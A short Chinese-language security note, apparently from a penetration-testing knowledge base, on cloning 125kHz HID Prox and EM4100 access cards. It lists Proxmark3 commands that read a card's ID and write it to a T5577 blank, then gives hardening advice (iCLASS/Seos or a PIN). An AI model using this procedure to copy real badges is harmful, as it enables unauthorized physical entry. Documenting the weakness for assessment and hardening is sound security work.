---
title: [近源] 125kHz HID Prox 卡克隆
cve: -
severity: medium
cvss: 6.1
product: HID Prox / EM4100（低频门禁卡）
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
低频卡只发 ID 不做认证，读出来写进空白卡即可克隆。

## 工具
```
Proxmark3
T5577 空白卡（可写低频）
```

## 流程
```bash
# 读卡
lf search

# 拿到 ID 后写入 T5577
lf t55xx write b0 d <hex>
lf t55xx detect
```

## 加固
```
换 HID iCLASS / Seos（有认证）
或加 PIN
```
